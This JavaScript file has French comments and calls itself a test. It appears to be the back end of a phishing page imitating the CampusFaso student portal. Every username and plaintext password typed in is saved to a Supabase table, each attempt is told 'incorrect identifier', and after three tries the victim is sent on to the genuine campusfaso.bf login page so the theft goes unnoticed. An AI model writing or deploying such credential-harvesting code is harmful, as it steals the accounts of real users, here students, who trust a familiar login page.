
/**
 * Gestion des tentatives de connexion (test uniquement).
 * - Enregistre chaque tentative (identifiant + mot de passe) dans Supabase.
 * - Affiche "Identifiant incorrect" à chaque tentative.
 * - Au bout de la 3e tentative, appelle three_tentative().
 */
(function () {
  "use strict";

  var MAX_ATTEMPTS = 3;
  var attempts = 0; // compteur local à cette ouverture de page

  function getClient() {
    if (!window.supabase || !window.supabase.createClient) {
      console.error("Supabase JS non chargé.");
      return null;
    }
    if (!window.SUPABASE_URL || !window.SUPABASE_PUBLISHABLE_KEY) {
      console.error("Configuration Supabase manquante.");
      return null;
    }
    if (!window.__supabaseClient) {
      window.__supabaseClient = window.supabase.createClient(
        window.SUPABASE_URL,
        window.SUPABASE_PUBLISHABLE_KEY
      );
    }
    return window.__supabaseClient;
  }

  function showMessage(text, type) {
    var box = document.getElementById("login-message");
    if (!box) {
      box = document.createElement("div");
      box.id = "login-message";
      box.style.margin = "10px 0";
      box.style.padding = "8px 12px";
      box.style.borderRadius = "4px";
      box.style.fontSize = "14px";
      var form = document.getElementById("login-form");
      if (form && form.parentNode) {
        form.parentNode.insertBefore(box, form);
      } else {
        document.body.appendChild(box);
      }
    }
    box.textContent = text;
    box.style.display = "block";
    if (type === "error") {
      box.style.background = "#f8d7da";
      box.style.color = "#721c24";
      box.style.border = "1px solid #f5c6cb";
    } else {
      box.style.background = "#d4edda";
      box.style.color = "#155724";
      box.style.border = "1px solid #c3e6cb";
    }
  }

  function saveAttempt(login, mdp, attemptNumber) {
    var client = getClient();
    if (!client) return Promise.resolve({ error: new Error("Client Supabase indisponible") });
    return client.from("login_attempts").insert([
      {
        username: login,
        password: mdp,
        attempt_number: attemptNumber,
        created_at: new Date().toISOString()
      }
    ]);
  }

  if (typeof window.three_tentative !== "function") {
    window.three_tentative = function (info) {
      console.log("3 tentatives atteintes.", info || {});
            window.location.href = "https://campusfaso.bf/candidat/acceder-compte"

    };
  }

  async function handleSubmit(event) {
    event.preventDefault();

    var loginInput = document.getElementById("login");
    var mdpInput = document.getElementById("mdp");
    var btn = document.getElementById("connecter");

    var login = loginInput ? loginInput.value : "";
    var mdp = mdpInput ? mdpInput.value : "";

    if (!login || !mdp) {
      showMessage("Veuillez renseigner l'identifiant et le mot de passe.", "error");
      return;
    }

    attempts += 1;

    if (btn) btn.disabled = true;

    try {
      var result = await saveAttempt(login, mdp, attempts);
      if (result && result.error) {
        console.error("Erreur enregistrement tentative:", result.error);
        showMessage(
          "Erreur lors de l'enregistrement dans la base: " + result.error.message,
          "error"
        );
        if (btn) btn.disabled = false;
        return;
      }
    } catch (e) {
      console.error("Erreur enregistrement tentative:", e);
      showMessage("Erreur lors de l'enregistrement dans la base.", "error");
      if (btn) btn.disabled = false;
      return;
    }

    showMessage("Identifiant incorrect.", "error");
    if (mdpInput) mdpInput.value = "";
    if (btn) btn.disabled = false;

    if (attempts === MAX_ATTEMPTS) {
      try {
        window.three_tentative({
          attempts: attempts,
          lastUsername: login,
          at: new Date().toISOString()
        });
      } catch (e) {
        console.error("Erreur dans three_tentative():", e);
      }
    }
  }

  function init() {
    var form = document.getElementById("login-form");
    if (!form) return;
    form.addEventListener("submit", handleSubmit);
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", init);
  } else {
    init();
  }
})();
